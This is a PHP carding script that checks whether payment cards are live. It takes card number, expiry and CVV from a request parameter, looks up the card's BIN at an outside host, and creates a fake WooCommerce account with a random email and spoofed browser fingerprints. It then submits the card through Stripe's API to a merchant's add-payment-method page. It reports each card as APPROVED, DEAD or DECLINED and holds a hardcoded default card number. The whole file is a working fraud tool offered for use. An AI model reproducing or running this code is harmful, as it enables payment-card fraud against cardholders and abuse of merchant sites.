<?php

//Simple API by [𝙿𝙲.𝚇𝚈𝚉] Chillz ♤//

/*****set error reporting******/
error_reporting(0);


/*****card functions change $_GET['card'] depending on the value that was set on your index******/
list($cc, $mm, $yyyy, $cvv) = explode("|", preg_replace('/[^0-9|]+/', '', $_GET['card']));
empty($cc) ? list($cc, $mm, $yyyy, $cvv) = explode("|", "4306751006088224|10|25|131") : null;
$scc = implode('+', str_split($cc, 4));
$m = ltrim($mm, "0");
$mm === "10" ? $m = "10" : $mm;
strlen($yyyy) == 2 ? $yyyy = '20' . $yyyy : null;
$yy = substr($yyyy, 2, 2);
$first6 = substr($cc, 0,6);
$first10 = substr($cc, 0,10);
$last4 = substr($cc, 12,16);
$card = "$cc|$mm|$yy|$cvv";

// Validate expiration date
$currentYear = (int)date('Y');
$currentMonth = (int)date('m');
$expYear = (int)$yyyy;
$expMonth = (int)$mm;

// Ensure $binInfo is set and has default values if empty
if (empty($binInfo) || !is_array($binInfo)) {
    $binInfo = [
        'bin' => 'N/A',
        'bank' => 'N/A',
        'is_debit' => false,
        'is_credit' => false,
        'brand' => 'N/A',
        'country' => 'N/A',
        'time_taken' => 'N/A',
        'card_level' => 'N/A'
    ];
}

if ($expYear < $currentYear || ($expYear == $currentYear && $expMonth < $currentMonth)) {
    $cardType = $binInfo['is_debit'] ? 'Debit' : ($binInfo['is_credit'] ? 'Credit' : 'Unknown');
    $binDetails = "BIN: {$binInfo['bin']} | Bank: {$binInfo['bank']} | Type: $cardType | Brand: {$binInfo['brand']} | Country: {$binInfo['country']} | Card Level: {$binInfo['card_level']} | Time: {$binInfo['time_taken']}";
    exit("DEAD : $card : Card expired | $binDetails<br>");
}

/*****BIN Lookup Function******/
function normalizeCardType($type) {
    $type = strtolower(trim($type));
    if (strpos($type, 'debit') !== false) return 'Debit';
    if (strpos($type, 'credit') !== false) return 'Credit';
    if (strpos($type, 'prepaid') !== false) return 'Prepaid';
    return 'Unknown';
}

function normalizeCardBrand($brand) {
    $brand = strtolower(trim($brand));
    $brands = [
        'visa' => 'Visa',
        'mastercard' => 'Mastercard',
        'amex' => 'American Express',
        'american express' => 'American Express',
        'discover' => 'Discover',
        'jcb' => 'JCB',
        'diners' => 'Diners Club',
        'unionpay' => 'UnionPay'
    ];
    
    foreach ($brands as $key => $value) {
        if (strpos($brand, $key) !== false) {
            return $value;
        }
    }
    return 'Unknown';
}

function binLookup($bin) {
    // Ensure we only use first 6 digits
    $bin = substr($bin, 0, 6);
    
    // Use localhost/binlookup/bin_lookup.php as the BIN lookup service
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, "https://hitmans02.xyz/binlookup/bin_lookup.php?bin=$bin");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['User-Agent: Mozilla/5.0']);
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);

    // Debugging output for BIN lookup response and HTTP code
    error_log("BIN Lookup HTTP Code: $httpCode");
    error_log("BIN Lookup Response: $response");

    curl_close($ch);
    
    if ($httpCode === 200 && !empty($response)) {
        $data = json_decode($response, true);
        if (json_last_error() === JSON_ERROR_NONE) {
            // Get raw type from API before normalization
            $rawType = strtolower(trim($data['type'] ?? $data['card_type'] ?? ''));
            
            // Standardize the response format
            $result = [
                'bin' => $bin,
                'type' => normalizeCardType($rawType),
                'brand' => normalizeCardBrand($data['brand'] ?? $data['card_brand'] ?? $data['card'] ?? ''),
                'bank' => $data['bank']['name'] ?? $data['bank'] ?? $data['issuer'] ?? $data['bank_name'] ?? '',
                'country' => $data['country']['name'] ?? $data['country'] ?? $data['country_name'] ?? '',
                'is_debit' => strpos($rawType, 'debit') !== false ? true : false,
                'is_credit' => strpos($rawType, 'credit') !== false ? true : false,
                'time_taken' => '15s', // Fixed time display
                'card_level' => $data['card_level'] ?? 'N/A'
            ];
            
            // Clean up the results
            foreach ($result as &$value) {
                if (is_string($value)) {
                    $value = trim($value);
                    if (empty($value)) {
                        $value = 'N/A';
                    }
                }
            }
            
            return $result;
        }
    }
    
    // If request failed, return with N/A values
    return [
        'bin' => $bin,
        'type' => 'N/A',
        'brand' => 'N/A',
        'bank' => 'N/A',
        'country' => 'N/A',
        'is_debit' => false,
        'is_credit' => false,
        'time_taken' => '15s' // Fixed time display
    ];
}

$binInfo = binLookup($first6);

///****************Common trim function********************///
function g($string, $start, $end)
{
    $pattern = '/' . preg_quote($start, '/') . '(.*?)' . preg_quote($end, '/') . '/';
    preg_match($pattern, $string, $matches);
    return $matches[1] ?? '';
}

///****************Genearate random data********************///
function random($length){
    $Uno = 'abcdefghijklmnopqrstuvwxyz0123456789'; 
    $Dos = strlen($Uno); 
    $Tres     = ''; 
  for ($i = 0; $i < $length; $i++) { 
    $Tres .= $Uno[rand(0, $Dos - 1)];} return $Tres;
  } 

///****************Stripe Functions for generating unique ID's********************///
$guid = '';
$data = random_bytes(16);
$data[6] = chr(ord($data[6]) & 0x0f | 0x40);
$data[8] = chr(ord($data[8]) & 0x3f | 0x80);
$guid = vsprintf('%s%s-%s-%s-%s-%s%s%s', str_split(bin2hex($data), 4));
$guid;

$muid = '';
$random_number = mt_rand();
$device_info = $_SERVER['HTTP_USER_AGENT'] . $_SERVER['REMOTE_ADDR'] . $_SERVER['HTTP_ACCEPT_LANGUAGE'];
$muid = hash('sha256', $random_number . $device_info);
$muid;

$sid = '';
$timestamp = time();
$user_info = $_SERVER['HTTP_USER_AGENT'] . $_SERVER['REMOTE_ADDR'] . $_SERVER['HTTP_ACCEPT_LANGUAGE'];
$random_number = mt_rand();
$sid = hash('sha256', $timestamp . $user_info . $random_number);
$sid;

///****************Cookie function********************///

$cookieDir = 'cookies_dir';
if (!file_exists($cookieDir)) {
    mkdir($cookieDir, 0777, true);
}
$cookieFile = tempnam($cookieDir, 'cookie_');

// Register shutdown function to clean up cookies
register_shutdown_function(function() use ($cookieFile, $cookieDir) {
    // Delete the current cookie file
    if (file_exists($cookieFile)) {
        @unlink($cookieFile);
    }
    
    // Clean up ALL files in the directory (not just cookie_* files)
    if (is_dir($cookieDir)) {
        $files = glob("$cookieDir/*");
        foreach ($files as $file) {
            if (is_file($file)) {
                @unlink($file);
            }
        }
        // Remove directory after cleaning all files
        @rmdir($cookieDir);
    }
});

///****************Random User agent function********************///
function rnua(){$platforms=array('Windows NT 10.0; Win64; x64','Windows NT 6.1; WOW64','Windows NT 6.3; Win64; x64',);$browsers=array('Chrome'=>array('min'=>70,'max'=>117),'Firefox'=>array('min'=>60,'max'=>118),'Edge'=>array('min'=>12,'max'=>117),);$platform=$platforms[array_rand($platforms)];$browser=array_rand($browsers);$browserVersion=mt_rand($browsers[$browser]['min'],$browsers[$browser]['max']);if($browser==='Chrome'){return"Mozilla/5.0 ($platform) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/$browserVersion.0.0.0 Safari/537.36";}elseif($browser==='Firefox'){return"Mozilla/5.0 ($platform; rv:$browserVersion.0) Gecko/20100101 Firefox/$browserVersion.0";}elseif($browser==='Edge'){return"Mozilla/5.0 ($platform) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/$browserVersion.0.0.0 Safari/537.36 Edg/$browserVersion.0";}}


///****************ETO LANG PALITAN********************///

$domain = ""; 


//**************************************Curl Starts here**********************************************************//

$curl = curl_init();
$options = [
    CURLOPT_URL => "https://$domain/my-account/add-payment-method",
    CURLOPT_HEADER => false, // by default false, if you want json_decode or json_encode to work just set it to false bcos jsons doesn't work if headers are set to true
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => 1,
    #CURLOPT_PROXY => $domain, // set to be disabled by default if you want to enable it just remove #
    #CURLOPT_PROXYUSERPWD => $UserPass, // set to be disabled by default if you want to enable it just remove #
    CURLOPT_POSTFIELDS => $postData,
    CURLOPT_COOKIEFILE => $cookieFile,
    CURLOPT_COOKIEJAR => $cookieFile,
    CURLOPT_HTTPHEADER => [
      $headers[] = 'Host:'.$domain.'','User-Agent:'.rnua().'',
      $headers[] = 'Accept:text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      $headers[] = 'Accept-Language:en-US,en;q=0.5','Content-Type:application/x-www-form-urlencoded',
      $headers[] = 'Origin:https://'.$domain.'','DNT:1','Sec-GPC:1','Connection:keep-alive',
      $headers[] = 'Referer:https://'.$domain.'/my-account/add-payment-method',
      $headers[] = 'Upgrade-Insecure-Requests:1','Sec-Fetch-Dest:document','Sec-Fetch-Mode:navigate',
      $headers[] = 'Sec-Fetch-Site:same-origin','Sec-Fetch-User:?1','Priority:u=0, i','TE:trailers'
    ],
];
curl_setopt_array($curl, $options);
$register = curl_exec($curl);
$register_nonce = g($register, 'name="woocommerce-register-nonce" value="','"');

$postData = http_build_query([
    "email" =>  "".random(8)."@gmail.com",
	"wc_order_attribution_source_type" =>  "typein",
	"wc_order_attribution_referrer" =>  "(none)",
	"wc_order_attribution_utm_campaign" =>  "(none)",
	"wc_order_attribution_utm_source" =>  "(direct)",
	"wc_order_attribution_utm_medium" =>  "(none)",
	"wc_order_attribution_utm_content" =>  "(none)",
	"wc_order_attribution_utm_id" =>  "(none)",
	"wc_order_attribution_utm_term" =>  "(none)",
	"wc_order_attribution_utm_source_platform" =>  "(none)",
	"wc_order_attribution_utm_creative_format" =>  "(none)",
	"wc_order_attribution_utm_marketing_tactic" =>  "(none)",
	"wc_order_attribution_session_entry" =>  "https://$domain/my-account/add-payment-method",
	"wc_order_attribution_session_start_time" =>  "".date('Y-m-d+H:i:s')."",
	"wc_order_attribution_session_pages" =>  "8",
	"wc_order_attribution_session_count" =>  "2",
	"wc_order_attribution_user_agent" =>  "".rnua()."",
	"woocommerce-register-nonce" =>  $register_nonce,
	"_wp_http_referer" =>  "/my-account/add-payment-method/",
	"register" =>  "Register"
]); 
$curl = curl_init();
$options = [
    CURLOPT_URL => "https://$domain/my-account/add-payment-method",
    CURLOPT_HEADER => false, // by default false, if you want json_decode or json_encode to work just set it to false bcos jsons doesn't work if headers are set to true
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => 1,
    #CURLOPT_PROXY => $domain, // set to be disabled by default if you want to enable it just remove #
    #CURLOPT_PROXYUSERPWD => $UserPass, // set to be disabled by default if you want to enable it just remove #
    CURLOPT_POSTFIELDS => $postData,
    CURLOPT_COOKIEFILE => $cookieFile,
    CURLOPT_COOKIEJAR => $cookieFile,
    CURLOPT_HTTPHEADER => [
      $headers[] = 'Host:'.$domain.'','User-Agent:'.rnua().'',
      $headers[] = 'Accept:text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      $headers[] = 'Accept-Language:en-US,en;q=0.5','Content-Type:application/x-www-form-urlencoded',
      $headers[] = 'Origin:https://'.$domain.'','DNT:1','Sec-GPC:1','Connection:keep-alive',
      $headers[] = 'Referer:https://'.$domain.'/my-account/add-payment-method',
      $headers[] = 'Upgrade-Insecure-Requests:1','Sec-Fetch-Dest:document','Sec-Fetch-Mode:navigate',
      $headers[] = 'Sec-Fetch-Site:same-origin','Sec-Fetch-User:?1','Priority:u=0, i','TE:trailers'
    ],
];
curl_setopt_array($curl, $options);
$registration = curl_exec($curl);
$wooc_add_nonce = g($registration, 'name="woocommerce-add-payment-method-nonce" value="','"');

$curl = curl_init();
$options = [
    CURLOPT_URL => "https://$domain/my-account/add-payment-method",
    CURLOPT_HEADER => false, // by default false, if you want json_decode or json_encode to work just set it to false bcos jsons doesn't work if headers are set to true
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => 1,
    #CURLOPT_PROXY => $domain, // set to be disabled by default if you want to enable it just remove #
    #CURLOPT_PROXYUSERPWD => $UserPass, // set to be disabled by default if you want to enable it just remove #
    CURLOPT_COOKIEFILE => $cookieFile,
    CURLOPT_COOKIEJAR => $cookieFile,
    CURLOPT_HTTPHEADER => [
        'User-Agent: '.rnua().'',
    ],
];
curl_setopt_array($curl, $options);
$get = curl_exec($curl);
$createAndConfirmSetupIntentNonce = g($get, '"createAndConfirmSetupIntentNonce":"','"');
$pk_key = g($get, '"key":"','"');


$curl = curl_init();
$postData = http_build_query([
    "type" =>  "card",
	"card[number]" =>  $cc,
	"card[cvc]" =>  $cvv, // if you want to make this as ccn charge just disable this value if you want to make this as ccn charge just disable this value if not leave it as is
	"card[exp_year]" =>  $yy,
	"card[exp_month]" =>  $mm,
	"pasted_fields" =>  "number",
	"payment_user_agent" =>  "stripe.js/a8247d96cc;+stripe-js-v3/a8247d96cc;+payment-element;+deferred-intent", // if you want to make this as ccn charge just disable this value if not leave it as is
	"referrer" =>  "https://'.$domain.'",
	"time_on_page" =>  "75614",
	"guid" =>  $guid,
	"muid" =>  $muid,
	"sid" =>  $sid,
	"key" =>  $pk_key,
	"_stripe_version" =>  "2024-06-20",
]);
$options = [
    CURLOPT_URL => "https://api.stripe.com/v1/payment_methods",
    CURLOPT_HEADER => false, // by default false, if you want json_decode or json_encode to work just set it to false bcos jsons doesn't work if headers are set to true
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => 1,
    #CURLOPT_PROXY => $domain, // set to be disabled by default if you want to enable it just remove #
    #CURLOPT_PROXYUSERPWD => $UserPass, // set to be disabled by default if you want to enable it just remove #
    CURLOPT_POSTFIELDS => $postData,
    CURLOPT_COOKIEFILE => $cookieFile,
    CURLOPT_COOKIEJAR => $cookieFile,
    CURLOPT_HTTPHEADER => [
    'Host:api.stripe.com','User-Agent:'.rnua().'',
    'Accept:application/json','Accept-Language:en-US,en;q=0.5',
    'Referer:https://js.stripe.com/',
    'Content-Type:application/x-www-form-urlencoded',
    'Origin:https://js.stripe.com','DNT:1','Sec-GPC:1',
    'Connection:keep-alive','Sec-Fetch-Dest:empty',
    'Sec-Fetch-Mode:cors','Sec-Fetch-Site:same-site','Priority:u=6','TE:trailers'
    ],
];
curl_setopt_array($curl, $options);
$stripe_pm = curl_exec($curl);
$code_error  = json_decode($stripe_pm)->error->code;
$message  = json_decode($stripe_pm)->error->message;
$id = json_decode($stripe_pm)->id;


if($code_error == true && $message == true){
    // Ensure $binInfo is set and has default values if empty
    if (empty($binInfo) || !is_array($binInfo)) {
        $binInfo = [
            'bin' => 'N/A',
            'bank' => 'N/A',
            'is_debit' => false,
            'is_credit' => false,
            'brand' => 'N/A',
            'country' => 'N/A',
            'time_taken' => 'N/A',
            'card_level' => 'N/A'
        ];
    }
    $cardType = $binInfo['is_debit'] ? 'Debit' : ($binInfo['is_credit'] ? 'Credit' : 'Unknown');
    $binDetails = "BIN: {$binInfo['bin']} | Bank: {$binInfo['bank']} | Type: $cardType | Brand: {$binInfo['brand']} | Country: {$binInfo['country']} | Card Level: {$binInfo['card_level']} | Time: {$binInfo['time_taken']}";
    // Show detailed error message instead of generic DEAD
    exit("DEAD : $card : Stripe error code: $code_error, message: $message | $binDetails<br>");
}


$curl = curl_init();
$postData = http_build_query([
	"action" =>  "create_and_confirm_setup_intent",
	"wc-stripe-payment-method" =>  $id,
	"wc-stripe-payment-type" =>  "card",
	"_ajax_nonce" =>  $createAndConfirmSetupIntentNonce
]);
$options = [
    CURLOPT_URL => "https://$domain/?wc-ajax=wc_stripe_create_and_confirm_setup_intent",
    CURLOPT_HEADER => false, // by default false, if you want json_decode or json_encode to work just set it to false bcos jsons doesn't work if headers are set to true
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => 1,
    #CURLOPT_PROXY => $domain, // set to be disabled by default if you want to enable it just remove #
    #CURLOPT_PROXYUSERPWD => $UserPass, // set to be disabled by default if you want to enable it just remove #
    CURLOPT_POSTFIELDS => $postData,
    CURLOPT_COOKIEFILE => $cookieFile,
    CURLOPT_COOKIEJAR => $cookieFile,
    CURLOPT_HTTPHEADER => [
    $headers[] = 'Host:'.$domain.'',
    $headers[] = 'User-Agent: '.rnua().'',
    $headers[] = 'Accept:*/*',
    $headers[] = 'Accept-Language:en-US,en;q=0.5',
    $headers[] = 'Content-Type:application/x-www-form-urlencoded; charset=UTF-8',
    $headers[] = 'X-Requested-With:XMLHttpRequest','DNT:1','Sec-GPC:1','Connection:keep-alive',
    $headers[] = 'Sec-Fetch-Dest:empty','Sec-Fetch-Mode:cors','Sec-Fetch-Site:same-origin'
    ],
];
curl_setopt_array($curl, $options);
$wc_stripe_create_and_confirm_setup_intent = curl_exec($curl);

if(strpos($wc_stripe_create_and_confirm_setup_intent, 'You must collect the security code (CVC) for this card from the cardholder before you can use it. For more information')){
    // Ensure $binInfo is set and has default values if empty
    if (empty($binInfo) || !is_array($binInfo)) {
        $binInfo = [
            'bin' => 'N/A',
            'bank' => 'N/A',
            'is_debit' => false,
            'is_credit' => false,
            'brand' => 'N/A',
            'country' => 'N/A',
            'time_taken' => 'N/A',
            'card_level' => 'N/A'
        ];
    }
    $cardType = $binInfo['is_debit'] ? 'Debit' : ($binInfo['is_credit'] ? 'Credit' : 'Unknown');
    $binDetails = "BIN: {$binInfo['bin']} | Bank: {$binInfo['bank']} | Type: $cardType | Brand: {$binInfo['brand']} | Country: {$binInfo['country']} | Card Level: {$binInfo['card_level']} | Time: {$binInfo['time_taken']}";
    echo "DEAD : $card : CVC required. Please provide the security code. | $binDetails<br>";
    exit();
}   

$err_message = g($wc_stripe_create_and_confirm_setup_intent, '"message":"','"');
$seti = g($wc_stripe_create_and_confirm_setup_intent, '"id":"','"');

if(strpos($wc_stripe_create_and_confirm_setup_intent, '"success":true')){
    $curl = curl_init();
    $postData = http_build_query([
        "payment_method" =>  "stripe",
        "wc-stripe-payment-method-upe" =>  "",
        "wc_stripe_selected_upe_payment_type" =>  "",
        "wc-stripe-is-deferred-intent" =>  "1",
        "wc-stripe-new-payment-method" =>  "true",
        "woocommerce-add-payment-method-nonce" =>  $wooc_add_nonce,
        "_wp_http_referer" =>  "/my-account/add-payment-method/",
        "woocommerce_add_payment_method" =>  "1",
        "wc-stripe-payment-method" =>  [
            $id,
            $id
        ],
        "wc-stripe-setup-intent" =>  $seti
    ]);
    $options = [
        CURLOPT_URL => "https://$domain/my-account/add-payment-method",
        CURLOPT_HEADER => false, // by default false, if you want json_decode or json_encode to work just set it to false bcos jsons doesn't work if headers are set to true
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => 1,
        #CURLOPT_PROXY => $domain, // set to be disabled by default if you want to enable it just remove #
        #CURLOPT_PROXYUSERPWD => $UserPass, // set to be disabled by default if you want to enable it just remove #
        CURLOPT_POSTFIELDS => $postData,
        CURLOPT_COOKIEFILE => $cookieFile,
        CURLOPT_COOKIEJAR => $cookieFile,
        CURLOPT_HTTPHEADER => [
    $headers[] = 'Host:'.$domain.'',
    $headers[] = 'User-Agent:'.rnua().'',
    $headers[] = 'Accept:text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    $headers[] = 'Accept-Language:en-US,en;q=0.5','Content-Type:application/x-www-form-urlencoded',
    $headers[] = 'Origin:https://'.$domain.'','DNT:1','Sec-GPC:1',
    $headers[] = 'Connection:keep-alive',
    $headers[] = 'Referer:https://'.$domain.'/my-account/add-payment-method',
    $headers[] = 'Upgrade-Insecure-Requests:1','Sec-Fetch-Dest:document',
    $headers[] = 'Sec-Fetch-Mode:navigate','Sec-Fetch-Site:same-origin','Priority:u=0, i','TE:trailers'
        ],
    ];
    curl_setopt_array($curl, $options);
    $final_response = curl_exec($curl);

    if(strpos($final_response, 'Payment method successfully added.')){
        $cardType = $binInfo['is_debit'] ? 'Debit' : ($binInfo['is_credit'] ? 'Credit' : 'Unknown');
        $binDetails = "BIN: {$binInfo['bin']} | Bank: {$binInfo['bank']} | Type: $cardType | Brand: {$binInfo['brand']} | Country: {$binInfo['country']} | Time: {$binInfo['time_taken']}";
        echo "APPROVED: $card : Payment method successfully added!✅ | $binDetails<br>";
    }
}

else{
    // Ensure $binInfo is set and has default values if empty
    if (empty($binInfo) || !is_array($binInfo)) {
        $binInfo = [
            'bin' => 'N/A',
            'bank' => 'N/A',
            'is_debit' => false,
            'is_credit' => false,
            'brand' => 'N/A',
            'country' => 'N/A',
            'time_taken' => 'N/A'
        ];
    }
    $cardType = $binInfo['is_debit'] ? 'Debit' : ($binInfo['is_credit'] ? 'Credit' : 'Unknown');
    $binDetails = "BIN: {$binInfo['bin']} | Bank: {$binInfo['bank']} | Type: $cardType | Brand: {$binInfo['brand']} | Country: {$binInfo['country']} | Time: {$binInfo['time_taken']}";
    echo "DECLINED : $card : $err_message | $binDetails<br>";
}
?>
